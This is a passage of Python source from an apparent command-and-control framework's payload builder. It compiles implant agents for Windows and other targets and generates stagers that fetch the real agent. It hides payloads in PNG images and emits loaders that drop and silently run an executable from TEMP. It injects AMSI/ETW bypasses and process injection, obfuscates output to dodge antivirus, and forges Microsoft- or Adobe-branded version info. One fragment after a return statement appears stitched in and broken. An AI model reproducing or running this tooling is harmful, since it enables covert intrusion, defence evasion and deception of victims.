            changed = False
            for var, val in byte_replacements.items():
                pattern = rf'(static\s+byte\[\]\s+{re.escape(var)}\s*=\s*)\{{[^}}]+\}}'
                replacement = rf'\g<1>{xor_encode(val)}'
                new_text = re.sub(pattern, replacement, src_text)
                if new_text != src_text:
                    src_text = new_text
                    changed = True
            for var, val in int_replacements.items():
                pattern = rf'(static\s+int\s+{re.escape(var)}\s*=\s*)\d+'
                new_text = re.sub(pattern, rf'\g<1>{val}', src_text)
                if new_text != src_text:
                    src_text = new_text
                    changed = True
            if changed:
                backup_path = csf.with_suffix('.cs.bak')
                shutil.copy(csf, backup_path)
                backups[csf] = backup_path
                csf.write_text(src_text)

        out_name = f"agent_{self.random_string(8)}_windows.exe"
        print(f"[*] Building C# agent for Windows x64 (framework-dependent)...")
        result = _sp.run(
            ['dotnet', 'publish', str(cs_src.parent / 'SvcHealth.csproj'),
             '-r', 'win-x64', '-c', 'Release',
             '--self-contained', 'false', '-p:PublishSingleFile=true'],
            cwd=str(cs_src.parent), capture_output=True, text=True, timeout=120
        )

        for csf, bak in backups.items():
            shutil.copy(bak, csf)
            os.remove(bak)

        if result.returncode != 0:
            return f"Error: {result.stderr[:200]}"

        built = cs_src.parent / 'bin' / 'Release' / 'net8.0' / 'win-x64' / 'publish' / 'SvcHealth.exe'
        if not built.exists():
            return f"Error: Built binary not found at {built}"

        out_path = self.output_dir / out_name
        shutil.copy(built, out_path)

        file_size = out_path.stat().st_size
        print(f"[+] C# agent compiled: {out_name} ({file_size/1024:.0f} KB)")
        return str(out_path)

    def generate_c_agent(self, c2_host: str, c2_port: int, encryption_key: str = 'SOCKPUPPETS_KEY_2026',
                          transport: str = 'http', beacon_interval: int = 60, beacon_jitter: int = 0,
                          unique_key: bool = True, evasion: bool = True) -> str:
        """Generate compiled C agent (Windows, MinGW cross-compiler)."""
        import subprocess as _sp
        import shutil
        c_src = Path(__file__).parent / 'agent_c' / 'agent.c'
        ghost_src = Path(__file__).parent / 'agent_c' / 'ghost_data.c'
        if not c_src.exists():
            return f"Error: C agent source not found at {c_src}"

        mingw = shutil.which('x86_64-w64-mingw32-gcc')
        if not mingw:
            return "Error: MinGW not found — install x86_64-w64-mingw32-gcc"

        if unique_key:
            encryption_key = self.generate_unique_encryption_key()
            if not hasattr(self, 'generated_keys'):
                self.generated_keys = []
            self.generated_keys.append(encryption_key)

        uris = {'register': '/submit-form', 'checkin': '/api/v1/update', 'results': '/upload'}
        ua = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        if self._malleable_profiles:
            profile_names = self._malleable_profiles['get_profile_names']()
            profile_name = random.choice(profile_names)
            uris = self._malleable_profiles['generate_uris'](profile_name)
            headers = self._malleable_profiles['generate_http_headers'](profile_name)
            ua = headers.get('User-Agent', ua)

        scheme = transport if transport in ('http', 'https') else 'http'
        use_https = '1' if scheme == 'https' else '0'

        with open(c_src, 'r') as f:
            src = f.read()

        replacements = {
            '{{C2_HOST}}': c2_host, '{{C2_PORT}}': str(c2_port),
            '{{ENCRYPTION_KEY}}': encryption_key,
            '{{BEACON_INTERVAL}}': str(beacon_interval), '{{BEACON_JITTER}}': str(beacon_jitter),
            '{{REGISTER_URI}}': uris['register'], '{{CHECKIN_URI}}': uris['checkin'],
            '{{RESULT_URI}}': uris['results'], '{{USE_HTTPS}}': use_https,
            '{{SERVER_X25519_PUB}}': __import__('crypto.handshake', fromlist=['ServerIdentity']).ServerIdentity.load().pub.hex(),
        }
        for k, v in replacements.items():
            src = src.replace(k, v)

        if not evasion:
            src = src.replace('evasion_run();', '/* evasion disabled */')

        tmp_c = c_src.parent / 'agent_tmp.c'
        with open(tmp_c, 'w') as f:
            f.write(src)

        out_name = f"agent_{self.random_string(8)}_windows.exe"
        out_path = self.output_dir / out_name

        src_files = [str(tmp_c)]
        evasion_src = c_src.parent / 'evasion.c'
        if evasion and evasion_src.exists():
            src_files.append(str(evasion_src))
        x25519_src = c_src.parent / 'x25519.c'
        if x25519_src.exists():
            src_files.append(str(x25519_src))
        hd_c = c_src.parent / 'hdesktop.c'
        if hd_c.exists():
            src_files.append(str(hd_c))
        if ghost_src.exists():
            src_files.append(str(ghost_src))

        build_cmd = [mingw] + src_files + [
            '-o', str(out_path),
            '-DPOLY_SEED=0x%04X' % random.randrange(0x10000),
            '-lwinhttp', '-lbcrypt', '-luser32', '-lgdi32', '-lwtsapi32', '-Os', '-mwindows',
        ]

        print(f"[*] Cross-compiling C agent for Windows x64...")
        result = _sp.run(build_cmd, capture_output=True, text=True, timeout=60)
        os.remove(tmp_c)

        if result.returncode != 0:
            return f"Error: {result.stderr[:200]}"

        file_size = out_path.stat().st_size
        file_hash = hashlib.sha256(open(out_path, 'rb').read()).hexdigest()[:12]
        print(f"[+] C agent compiled: {out_name} ({file_size/1024:.0f} KB)")
        print(f"[+] SHA256: {file_hash}...")
        hd_src = c_src.parent / 'hdcmd.c'
        run_src = c_src.parent / 'hdcmdrun.c'
        if hd_src.exists() and run_src.exists():
            hd_out = self.output_dir / 'hdcmd.exe'
            run_out = self.output_dir / 'hdcmdrun.exe'
            _sp.run([mingw, str(hd_src), '-o', str(hd_out), '-luser32', '-lgdi32', '-O2'],
                    capture_output=True, text=True, timeout=60)
            run_tmp = c_src.parent / 'hdcmdrun_tmp.c'
            run_tmp.write_text(run_src.read_text())
            _sp.run([mingw, str(run_tmp), '-o', str(run_out), '-lwtsapi32', '-ladvapi32', '-O2'],
                    capture_output=True, text=True, timeout=60)
            if run_tmp.exists():
                os.remove(run_tmp)
            if hd_out.exists() and run_out.exists():
                print(f"[+] Desktop helpers: {hd_out.name} {run_out.name}")
        return str(out_path)

    def generate_stager(self, stage_url: str, encryption_key: str = None,
                         mode: str = 'download', stego_url: str = '',
                         target_os: str = 'windows', target_arch: str = 'amd64') -> str:
        """Generate a staged loader — tiny clean binary that downloads the real agent.

        Like Cobalt Strike's Artifact Kit or Sliver's stagers.
        The stager itself has NO malicious code (expected 0/71 on VT).

        Args:
            stage_url: URL to download the encrypted agent from
            encryption_key: AES key to decrypt the downloaded payload
            mode: 'download' (HTTPS fetch) or 'stego' (extract from image)
            stego_url: URL of the stego image (if mode='stego')
            target_os: Target OS
            target_arch: Target architecture
        """
        import subprocess as _sp

        stager_src = Path(__file__).parent / 'agent_go' / 'stager.go'
        if not stager_src.exists():
            return f"Error: stager.go not found"

        if encryption_key is None:
            encryption_key = self.generate_unique_encryption_key()
            if not hasattr(self, 'generated_keys'):
                self.generated_keys = []
            self.generated_keys.append(encryption_key)

        with open(stager_src, 'r') as f:
            src = f.read()

        # Replace placeholders
        src = src.replace('{{STAGE_URL}}', stage_url)
        src = src.replace('{{STAGE_KEY}}', encryption_key)
        src = src.replace('{{STAGE_MODE}}', mode)
        src = src.replace('{{STEGO_URL}}', stego_url or stage_url)

        # Write temp source
        tmp_src = self.output_dir / 'stager_tmp.go'
        with open(tmp_src, 'w') as f:
            f.write(src.replace('// +build ignore\n\n', ''))

        ext = '.exe' if target_os == 'windows' else ''
        out_name = f"stager_{self.random_string(8)}_{target_os}{ext}"
        out_path = self.output_dir / out_name

        env = os.environ.copy()
        env['GOOS'] = target_os
        env['GOARCH'] = target_arch
        env['CGO_ENABLED'] = '0'

        result = _sp.run(
            ['go', 'build', '-ldflags', '-s -w', '-trimpath', '-o', str(out_path), str(tmp_src)],
            env=env, capture_output=True, text=True, timeout=60
        )
        os.remove(tmp_src)

        if result.returncode != 0:
            return f"Error: {result.stderr[:200]}"

        file_size = out_path.stat().st_size
        print(f"[+] Stager compiled: {out_name} ({file_size/1024:.0f} KB)")
        print(f"[+] Mode: {mode} | Key: {encryption_key[:16]}...")
        print(f"[+] Stage URL: {stage_url}")
        if mode == 'stego':
            print(f"[+] Stego image: {stego_url}")
        return str(out_path)

    def generate_stego_payload(self, agent_path: str, encryption_key: str,
                                 image_path: str = None, method: str = 'append') -> str:
        """Embed an agent binary into a PNG image using steganography.

        Args:
            agent_path: Path to the compiled agent binary
            encryption_key: AES key for payload encryption
            image_path: Path to carrier PNG (generates one if None)
            method: 'append' (after IEND) or 'chunk' (tEXt metadata)
        """
        sys.path.insert(0, str(Path(__file__).parent))
        from stego import encrypt_payload, embed_append, embed_chunk, generate_carrier_image

        with open(agent_path, 'rb') as f:
            payload = f.read()

        encrypted = encrypt_payload(payload, encryption_key)

        if image_path is None:
            carrier = generate_carrier_image()
            image_path = str(self.output_dir / 'carrier.png')
            with open(image_path, 'wb') as f:
                f.write(carrier)

        output_path = str(self.output_dir / f'stego_{self.random_string(8)}.png')

        if method == 'chunk':
            embed_chunk(image_path, encrypted, output_path)
        else:
            embed_append(image_path, encrypted, output_path)

        print(f"[+] Stego image: {output_path}")
        print(f"    Payload: {len(payload)} bytes -> {len(encrypted)} bytes encrypted")
        print(f"    Image: {os.path.getsize(output_path)} bytes")
        print(f"    Method: {method}")
        return output_path

    def generate_shellcode_blob(self, c2_host: str, c2_port: int,
                                  encryption_key: str = None,
                                  transport: str = 'https',
                                  beacon_interval: int = 60,
                                  target_arch: str = 'amd64',
                                  output_format: str = 'raw') -> str:
        """Generate raw shellcode from the Go agent for BYO-loader/BYO-C2 use.

        Compiles the Go agent, then wraps it in a position-independent
        shellcode stub. Output formats: raw, c, python, powershell, csharp.

        This lets operators use their own loaders, injectors, or C2 frameworks
        to deliver and execute the SockPuppets agent.
        """
        # First compile the Go agent
        agent_path = self.generate_go_agent(
            c2_host, c2_port, encryption_key=encryption_key or 'SOCKPUPPETS_KEY_2026',
            transport=transport, beacon_interval=beacon_interval,
            target_os='windows', target_arch=target_arch, garble=True
        )
        if agent_path.startswith('Error'):
            return agent_path

        with open(agent_path, 'rb') as f:
            pe_data = f.read()

        # XOR-encrypt the PE
        xor_key = os.urandom(16)
        encrypted_pe = bytes(b ^ xor_key[i % 16] for i, b in enumerate(pe_data))

        sc_name = f"shellcode_{self.random_string(8)}_{target_arch}"

        if output_format == 'raw':
            out_path = self.output_dir / f"{sc_name}.bin"
            # Write: key(16) + pe_length(4) + encrypted_pe
            with open(out_path, 'wb') as f:
                f.write(xor_key)
                f.write(struct.pack('<I', len(pe_data)))
                f.write(encrypted_pe)

        elif output_format == 'c':
            hex_key = ', '.join(f'0x{b:02x}' for b in xor_key)
            hex_pe = ', '.join(f'0x{b:02x}' for b in encrypted_pe[:200]) + ' /* ... */'
            out_path = self.output_dir / f"{sc_name}.h"
            with open(out_path, 'w') as f:
                f.write(f'unsigned char xor_key[] = {{ {hex_key} }};\n')
                f.write(f'unsigned int pe_length = {len(pe_data)};\n')
                f.write(f'unsigned char encrypted_pe[] = {{ {hex_pe} }};\n')
                f.write(f'// Total size: {len(encrypted_pe)} bytes\n')
                f.write(f'// Decrypt: for(int i=0; i<pe_length; i++) pe[i] = encrypted_pe[i] ^ xor_key[i%16];\n')

        elif output_format == 'python':
            out_path = self.output_dir / f"{sc_name}.py"
            import base64 as _b64
            b64_key = _b64.b64encode(xor_key).decode()
            b64_pe = _b64.b64encode(encrypted_pe).decode()
            with open(out_path, 'w') as f:
                f.write(f'import base64, ctypes, os\n')
                f.write(f'key = base64.b64decode("{b64_key}")\n')
                f.write(f'enc = base64.b64decode("{b64_pe}")\n')
                f.write(f'pe = bytes(enc[i] ^ key[i%16] for i in range(len(enc)))\n')
                f.write(f'# Write and execute, or inject into memory\n')
                f.write(f'tmp = os.path.join(os.environ.get("TEMP","/tmp"), ".svc_update")\n')
                f.write(f'with open(tmp, "wb") as f: f.write(pe)\n')
                f.write(f'os.chmod(tmp, 0o755) if os.name != "nt" else None\n')
                f.write(f'os.system(tmp)\n')

        elif output_format == 'powershell':
            out_path = self.output_dir / f"{sc_name}.ps1"
            import base64 as _b64
            b64_key = _b64.b64encode(xor_key).decode()
            b64_pe = _b64.b64encode(encrypted_pe).decode()
            with open(out_path, 'w') as f:
                f.write(f'$key = [Convert]::FromBase64String("{b64_key}")\n')
                f.write(f'$enc = [Convert]::FromBase64String("{b64_pe}")\n')
                f.write(f'$pe = New-Object byte[] $enc.Length\n')
                f.write(f'for ($i=0; $i -lt $enc.Length; $i++) {{ $pe[$i] = $enc[$i] -bxor $key[$i%16] }}\n')
                f.write(f'$tmp = "$env:TEMP\\.svc_update.exe"\n')
                f.write(f'[IO.File]::WriteAllBytes($tmp, $pe)\n')
                f.write(f'Start-Process -WindowStyle Hidden $tmp\n')

        elif output_format == 'csharp':
            out_path = self.output_dir / f"{sc_name}.cs"
            hex_key = string.join(', ', [f'0x{b:02x}' for b in xor_key]) if hasattr(string, 'join') else ', '.join(f'0x{b:02x}' for b in xor_key)
            with open(out_path, 'w') as f:
                f.write('using System;\nusing System.IO;\nusing System.Diagnostics;\n\n')
                f.write('class Loader {\n')
                f.write(f'    static byte[] key = new byte[] {{ {hex_key} }};\n')
                f.write(f'    static int peLen = {len(pe_data)};\n')
                f.write('    static void Main() {\n')
                f.write(f'        byte[] enc = Convert.FromBase64String("{_b64.b64encode(encrypted_pe).decode()}");\n')
                f.write('        byte[] pe = new byte[enc.Length];\n')
                f.write('        for (int i = 0; i < enc.Length; i++) pe[i] = (byte)(enc[i] ^ key[i%16]);\n')
                f.write('        string tmp = Path.Combine(Path.GetTempPath(), ".svc_update.exe");\n')
                f.write('        File.WriteAllBytes(tmp, pe);\n')
                f.write('        Process.Start(new ProcessStartInfo(tmp) { WindowStyle = ProcessWindowStyle.Hidden });\n')
                f.write('    }\n}\n')

        else:
            return f"Error: Unknown format {output_format}"

        print(f"[+] Shellcode blob: {out_path}")
        print(f"    PE size: {len(pe_data)} bytes")
        print(f"    Encrypted: {len(encrypted_pe)} bytes")
        print(f"    Format: {output_format}")
        print(f"    Usage: Decrypt with XOR key, write to disk or inject into memory")
        return str(out_path)

        if not template_path.exists():
            raise FileNotFoundError(f"Template not found: {template_path}")

        with open(template_path, 'r') as f:
            content = f.read()

        # Replace placeholders
        content = content.replace("{{C2_HOST}}", connect_host)
        content = content.replace("{{C2_PORT}}", str(connect_port))
        content = content.replace("{{ENCRYPTION_KEY}}", encryption_key)

        # Build evasion config and inject evasion code
        evasion_cfg = EvasionConfig(
            amsi=amsi, etw=etw, syscalls=syscalls,
            inject=inject, inject_target=inject_target,
            sleep_obf=sleep_obf, idle_encrypt=idle_encrypt, profile=profile,
        )
        evasion_blocks = get_all_evasion_code('powershell', evasion_cfg)

        all_placeholders = [
            'EVASION_CRYPTO', 'EVASION_AMSI', 'EVASION_ETW',
            'EVASION_SYSCALLS', 'EVASION_INJECT', 'EVASION_SLEEP',
            'TRANSPORT_BLOCK',
        ]
        for ph in all_placeholders:
            content = content.replace('{{' + ph + '}}', evasion_blocks.get(ph, ''))

        print(f"[*] AES-256-GCM encryption enabled (PowerShell)")
        if amsi:
            print(f"[*] AMSI bypass enabled (PowerShell)")
        if etw:
            print(f"[*] ETW patching enabled (PowerShell)")
        if syscalls:
            print(f"[*] {'Indirect' if syscalls == 'indirect' else 'Direct'} syscalls enabled (PowerShell)")
        if inject:
            print(f"[*] Process injection enabled ({inject}, PowerShell)")
        if sleep_obf:
            print(f"[*] Sleep obfuscation enabled ({sleep_obf}, PowerShell)")
        if profile != 'default':
            print(f"[*] Malleable C2 profile: {profile} (PowerShell)")

        if transport in ('http', 'https'):
            content = content.replace("{{C2_SCHEME}}", transport)
            content = content.replace("{{VERIFY_SSL}}", "false" if transport == 'https' else "true")
            content = content.replace("{{BEACON_INTERVAL}}", str(beacon_interval))
            content = content.replace("{{BEACON_JITTER}}", str(beacon_jitter))

        # Inject evasion module (AMSI, ETW, ntdll unhook, script block logging)
        if self._evasion_ps_code:
            evasion_block = self._prepare_powershell_evasion()
            # Insert at the top of the script
            content = evasion_block + content
            print(f"[*] Injected PS evasion: AMSI bypass, ETW bypass, ntdll unhook, ScriptBlock bypass")

        # Inject malleable C2 profile for HTTP transport
        if self._malleable_profiles and transport in ('http', 'https'):
            content = self._inject_malleable_profile(content, transport)

        # Apply polymorphic obfuscation
        content = self.obfuscate_powershell(content)

        # Save agent
        transport_suffix = f"_{transport}" if transport != 'websocket' else ""
        output_file = self.output_dir / f"agent_{self.random_string(6)}{transport_suffix}.ps1"
        with open(output_file, 'w') as f:
            f.write(content)

        return str(output_file)

    def generate_javascript_agent(self, c2_host: str, c2_port: int, encryption_key: str = 'SOCKPUPPETS_KEY_2026',
                                   profile: str = 'default',
                                   redirector: str = None,
                                    transport: str = 'websocket', beacon_mode: bool = False,
                                    beacon_interval: int = 60, beacon_jitter: int = 0) -> str:
        """Generate JavaScript (Node.js) agent"""
        # Resolve redirector — agents connect to redirector, not team server directly
        connect_host = c2_host
        connect_port = c2_port
        if redirector:
            from redirectors import load_redirector
            redir_config = load_redirector(redirector)
            if redir_config.domain:
                connect_host = redir_config.domain
            if redir_config.listen:
                listen_port = redir_config.listen.split(":")[-1]
                try:
                    connect_port = int(listen_port)
                except ValueError:
                    pass
            print(f"[*] JavaScript agent will connect via redirector: {connect_host}:{connect_port}")

        if transport in ('http', 'https'):
            template_path = self.templates_dir / "agent_http_template.js"
        else:
            template_path = self.templates_dir / "agent_template.js"

        if not template_path.exists():
            raise FileNotFoundError(f"Template not found: {template_path}")

        with open(template_path, 'r') as f:
            content = f.read()

        # Replace placeholders
        content = content.replace("{{C2_HOST}}", connect_host)
        content = content.replace("{{C2_PORT}}", str(connect_port))
        content = content.replace("{{ENCRYPTION_KEY}}", encryption_key)

        # Build evasion config and inject crypto + profile code
        evasion_cfg = EvasionConfig(profile=profile)
        evasion_blocks = get_all_evasion_code('javascript', evasion_cfg)

        for ph in ['EVASION_CRYPTO', 'TRANSPORT_BLOCK']:
            content = content.replace('{{' + ph + '}}', evasion_blocks.get(ph, ''))

        print(f"[*] AES-256-GCM encryption enabled (JavaScript)")
        if profile != 'default':
            print(f"[*] Malleable C2 profile: {profile} (JavaScript)")

        if transport in ('http', 'https'):
            content = content.replace("{{C2_SCHEME}}", transport)
            content = content.replace("{{VERIFY_SSL}}", "false" if transport == 'https' else "true")
            content = content.replace("{{BEACON_MODE}}", "true" if beacon_mode else "false")
            content = content.replace("{{BEACON_INTERVAL}}", str(beacon_interval))
            content = content.replace("{{BEACON_JITTER}}", str(beacon_jitter))

        # Apply polymorphic obfuscation
        content = self.obfuscate_javascript(content)

        # Save agent
        transport_suffix = f"_{transport}" if transport != 'websocket' else ""
        output_file = self.output_dir / f"agent_{self.random_string(6)}{transport_suffix}.js"
        with open(output_file, 'w') as f:
            f.write(content)

        return str(output_file)

    def generate_hta_agent(self, c2_host: str, c2_port: int, encryption_key: str = 'SOCKPUPPETS_KEY_2026',
                           profile: str = 'default',
                           redirector: str = None,
                            transport: str = 'websocket', beacon_interval: int = 60,
                            beacon_jitter: int = 0) -> str:
        """Generate HTA agent"""
        # Resolve redirector — agents connect to redirector, not team server directly
        connect_host = c2_host
        connect_port = c2_port
        if redirector:
            from redirectors import load_redirector
            redir_config = load_redirector(redirector)
            if redir_config.domain:
                connect_host = redir_config.domain
            if redir_config.listen:
                listen_port = redir_config.listen.split(":")[-1]
                try:
                    connect_port = int(listen_port)
                except ValueError:
                    pass
            print(f"[*] HTA agent will connect via redirector: {connect_host}:{connect_port}")

        if transport in ('http', 'https'):
            template_path = self.templates_dir / "agent_http_template.hta"
        else:
            template_path = self.templates_dir / "agent_template.hta"

        if not template_path.exists():
            raise FileNotFoundError(f"Template not found: {template_path}")

        with open(template_path, 'r') as f:
            content = f.read()

        # Replace placeholders
        content = content.replace("{{C2_HOST}}", connect_host)
        content = content.replace("{{C2_PORT}}", str(connect_port))
        content = content.replace("{{ENCRYPTION_KEY}}", encryption_key)

        # Build evasion config and inject crypto + profile code
        evasion_cfg = EvasionConfig(profile=profile)
        evasion_blocks = get_all_evasion_code('vbscript', evasion_cfg)

        for ph in ['EVASION_CRYPTO', 'TRANSPORT_BLOCK']:
            content = content.replace('{{' + ph + '}}', evasion_blocks.get(ph, ''))

        print(f"[*] AES-CBC+HMAC encryption enabled (HTA)")
        if profile != 'default':
            print(f"[*] Malleable C2 profile: {profile} (HTA)")

        if transport in ('http', 'https'):
            content = content.replace("{{C2_SCHEME}}", transport)
            content = content.replace("{{BEACON_INTERVAL}}", str(beacon_interval))
            content = content.replace("{{BEACON_JITTER}}", str(beacon_jitter))

        # Apply polymorphic obfuscation
        content = self.obfuscate_hta(content)

        # Save agent
        transport_suffix = f"_{transport}" if transport != 'websocket' else ""
        output_file = self.output_dir / f"agent_{self.random_string(6)}{transport_suffix}.hta"
        with open(output_file, 'w') as f:
            f.write(content)

        return str(output_file)

    def generate_fake_version_info(self) -> str:
        """Generate fake Windows version info for legitimacy"""
        fake_companies = ['Microsoft Corporation', 'Adobe Systems Inc', 'Oracle Corporation',
                         'Intel Corporation', 'NVIDIA Corporation', 'Dell Inc']
        fake_products = ['System Service', 'Update Manager', 'Configuration Tool',
                        'Helper Service', 'Background Task', 'Sync Service']

        version_template = f'''VSVersionInfo(
  ffi=FixedFileInfo(
    filevers=(1, {random.randint(0, 20)}, {random.randint(0, 9999)}, 0),
    prodvers=(1, {random.randint(0, 20)}, {random.randint(0, 9999)}, 0),
    mask=0x3f,
    flags=0x0,
    OS=0x40004,
    fileType=0x1,
    subtype=0x0,
    date=(0, 0)
  ),
  kids=[
    StringFileInfo(
      [
      StringTable(
        u'040904B0',
        [StringStruct(u'CompanyName', u'{random.choice(fake_companies)}'),
        StringStruct(u'FileDescription', u'{random.choice(fake_products)}'),
        StringStruct(u'FileVersion', u'1.{random.randint(0, 20)}.{random.randint(0, 9999)}.0'),
        StringStruct(u'InternalName', u'{self.random_string(8)}'),
        StringStruct(u'LegalCopyright', u'Copyright {random.randint(2020, 2026)}'),
        StringStruct(u'OriginalFilename', u'{self.random_string(8)}.exe'),
        StringStruct(u'ProductName', u'{random.choice(fake_products)}'),
        StringStruct(u'ProductVersion', u'1.{random.randint(0, 20)}.{random.randint(0, 9999)}.0')])
      ]),
    VarFileInfo([VarStruct(u'Translation', [1033, 1200])])
  ]
)
'''
        return version_template

    def compile_to_dll(self, python_file: str, arch: str = 'x64', upx: bool = True,
                       export_name: str = None) -> str:
        """Compile Python agent to DLL for DLL injection/hijacking

        NOTE: PyInstaller does not natively produce valid DLLs. This generates
        a PyInstaller executable renamed to .dll with a rundll32-compatible
        wrapper script. For true DLL output, compile on Windows with py2exe
        or use a C loader DLL that embeds the Python agent.

        Args:
            python_file: Path to Python file to compile
            arch: Target architecture (x86, x64)
            upx: Use UPX compression
            export_name: Custom export function name (default: random)
        """
        try:
            import PyInstaller.__main__

            output_name = Path(python_file).stem
            unique_name = f"{self.random_string(8)}"
            export_func = export_name or self.random_string(6)

            # Only Windows supports DLL compilation
            if sys.platform != 'win32':
                print(f"[!] DLL compilation requires Windows (current: {sys.platform})")
                print(f"[!] PyInstaller cannot produce valid DLLs natively")
                print(f"[*] Generating DLL wrapper source and spec for compilation on Windows...")
                # Generate the wrapper source for later compilation on Windows
                wrapper_path = self.output_dir / f"{unique_name}_dll_wrapper.py"
                with open(python_file, 'r') as f:
                    agent_code = f.read()
                wrapper_code = f'''# DLL Wrapper - Compile on Windows with: pyinstaller --onefile {wrapper_path.name}
# Then rename .exe to .dll for rundll32 usage
# For true DLL: use py2exe or a C loader
{agent_code}
'''
                with open(wrapper_path, 'w') as f:
                    f.write(wrapper_code)
                print(f"[*] DLL wrapper saved: {wrapper_path}")
                print(f"[*] To compile: transfer to Windows and run PyInstaller")
                return str(wrapper_path)

            dll_path = self.output_dir / f"{unique_name}_{arch}.dll"

            # Create DLL hook script
            hook_script = self.output_dir / 'build' / f'dll_hook_{unique_name}.py'
            hook_script.parent.mkdir(exist_ok=True, parents=True)

            hook_content = f'''
import ctypes
import threading

def {export_func}():
    """DLL export function"""
    threading.Thread(target=_main, daemon=True).start()
    return 1

def DllMain(hinstDLL, fdwReason, lpvReserved):
    """DLL entry point"""
    if fdwReason == 1:  # DLL_PROCESS_ATTACH
        threading.Thread(target=_main, daemon=True).start()
    return True

def _main():
    """Main agent execution"""
    import sys
    sys.path.insert(0, '')
    try:
        from {output_name} import connect_to_server
        import asyncio
        asyncio.run(connect_to_server())
    except Exception as e:
        pass
'''
            with open(hook_script, 'w') as f:
                f.write(hook_content)

            # Generate fake version info
            version_file = self.output_dir / 'build' / f'version_{unique_name}.txt'
            with open(version_file, 'w') as f:
                f.write(self.generate_fake_version_info())

            # Build PyInstaller arguments for DLL
            args = [
                str(hook_script),
                '--onefile',
                '--clean',
                f'--distpath={self.output_dir}',
                '--name', unique_name + '_' + arch,
                '--specpath', str(self.output_dir / 'build'),
                '--workpath', str(self.output_dir / 'build'),
                '--strip',
                '--disable-windowed-traceback',
            ]

            # Add hidden imports
            args.extend([
                '--hidden-import', 'asyncio',
                '--hidden-import', 'websockets',
            ])

            # For DLL, we need to modify the spec file after initial creation
            if sys.platform == 'win32':
                # On Windows, compile as DLL
                args.extend([
                    '--noconsole',
                ])

            if upx:
                args.append('--upx-dir=.')
                print(f"[*] Enabling UPX compression for entropy")
            else:
                args.append('--noupx')

            if version_file.exists():
                args.extend(['--version-file', str(version_file)])

            print(f"[*] Compiling polymorphic DLL for {arch}...")
            print(f"[*] Export function: {export_func}")
            print(f"[*] Output name: {unique_name}_{arch}")

            # Run PyInstaller
            PyInstaller.__main__.run(args)

            # Rename .exe to .dll if on Windows
            exe_path = self.output_dir / f"{unique_name}_{arch}.exe"
            if exe_path.exists():
                exe_path.rename(dll_path)
                print(f"[+] Compiled DLL: {dll_path.name}")
            else:
                print(f"[!] Warning: Expected executable not found, check build output")
                return f"DLL compilation completed but file not found at expected path"

            # Clean up build artifacts
            build_dir = self.output_dir / 'build'
            if build_dir.exists():
                shutil.rmtree(build_dir)

            if dll_path.exists():
                file_size = dll_path.stat().st_size / 1024 / 1024  # MB
                file_hash = hashlib.sha256(open(dll_path, 'rb').read()).hexdigest()[:16]
                print(f"[+] DLL Size: {file_size:.2f} MB")
                print(f"[+] SHA256 (partial): {file_hash}")
                print(f"[*] Export: {export_func}()")
                print(f"[*] Usage: rundll32.exe {dll_path.name},{export_func}")
                return str(dll_path)
            else:
                return "DLL compilation failed"

        except ImportError:
            return "PyInstaller not installed. Install with: pip install pyinstaller"
        except Exception as e:
            return f"DLL compilation error: {str(e)}"

    def compile_to_exe(self, python_file: str, arch: str = 'x64', upx: bool = True,
                       add_data: list = None, icon: str = None) -> str:
        """Compile Python agent to executable with EDR evasion

        Args:
            python_file: Path to Python file to compile
            arch: Target architecture (x86, x64, arm64)
            upx: Use UPX compression (adds entropy)
            add_data: Additional data files to include
            icon: Path to icon file (.ico)
        """
        try:
            import PyInstaller.__main__

            output_name = Path(python_file).stem
            unique_name = f"{self.random_string(8)}"

            # Determine extension based on platform
            if sys.platform == 'win32':
                exe_path = self.output_dir / f"{unique_name}_{arch}.exe"
            elif sys.platform == 'darwin':
                exe_path = self.output_dir / f"{unique_name}_{arch}_macos"
            else:
                exe_path = self.output_dir / f"{unique_name}_{arch}_linux"

            # Generate fake version info for Windows
            version_file = None
            if sys.platform == 'win32':
                version_file = self.output_dir / 'build' / f'version_{unique_name}.txt'
                version_file.parent.mkdir(exist_ok=True, parents=True)
                with open(version_file, 'w') as f:
                    f.write(self.generate_fake_version_info())

            # Build PyInstaller arguments with EDR evasion
            args = [
                python_file,
                '--onefile',
                '--noconsole',  # No console window
                '--clean',
                f'--distpath={self.output_dir}',
                '--name', unique_name + '_' + arch,
                '--specpath', str(self.output_dir / 'build'),
                '--workpath', str(self.output_dir / 'build'),
                '--strip',  # Strip debug symbols
                '--disable-windowed-traceback',  # Disable traceback
            ]

            # Add UPX compression (adds entropy, helps evade some signatures)
            if upx:
                args.append('--upx-dir=.')
                print(f"[*] Enabling UPX compression for entropy")
            else:
                args.append('--noupx')

            # Add version file for legitimacy
            if version_file and version_file.exists():
                args.extend(['--version-file', str(version_file)])
                print(f"[*] Added fake version info for legitimacy")

            # Add icon if provided
            if icon and os.path.exists(icon):
                args.extend(['--icon', icon])

            # Add additional data files
            if add_data:
                for data in add_data:
                    args.extend(['--add-data', data])

            # Add runtime hooks to avoid static analysis
            args.extend([
                '--runtime-tmpdir', '.',  # Use current dir for runtime
            ])

            # Cross-compilation warning
            current_platform = sys.platform
            if current_platform != 'win32' and (python_file.endswith('_windows.py') or 'windows' in python_file):
                print(f"[!] Warning: Cross-compilation not supported by PyInstaller")
                print(f"[!] Current platform: {current_platform}. Executable will only run on {current_platform}")
                print(f"[*] For Windows EXE, compile the Python source on a Windows machine")
            elif current_platform == 'win32' and ('linux' in python_file or 'macos' in python_file):
                print(f"[!] Warning: Cross-compilation not supported by PyInstaller")
                print(f"[*] For Linux/macOS binaries, compile on the target platform")

            # Architecture-specific notes
            if arch == 'x86':
                print(f"[*] Compiling for x86 (32-bit)")
            elif arch == 'arm64':
                print(f"[*] Compiling for ARM64")

            print(f"[*] Compiling polymorphic executable for {arch}...")
            print(f"[*] Output name: {unique_name}_{arch}")
            PyInstaller.__main__.run(args)

            # Clean up build artifacts
            build_dir = self.output_dir / 'build'
            if build_dir.exists():
                shutil.rmtree(build_dir)

            # Check if output exists
            if exe_path.exists():
                file_size = exe_path.stat().st_size / 1024 / 1024  # MB
                file_hash = hashlib.sha256(open(exe_path, 'rb').read()).hexdigest()[:16]
                print(f"[+] Compiled: {exe_path.name} ({file_size:.2f} MB)")
                print(f"[+] SHA256 (partial): {file_hash}")
                print(f"[*] Polymorphic agent with unique binary signature")
                return str(exe_path)
            else:
                return f"Compilation completed but output not found at expected path"

        except ImportError:
            return "PyInstaller not installed. Install with: pip install pyinstaller"
        except Exception as e:
            return f"Compilation error: {str(e)}"

    def generate_shellcode(self, python_file: str, arch: str = 'x64', format: str = 'raw') -> str:
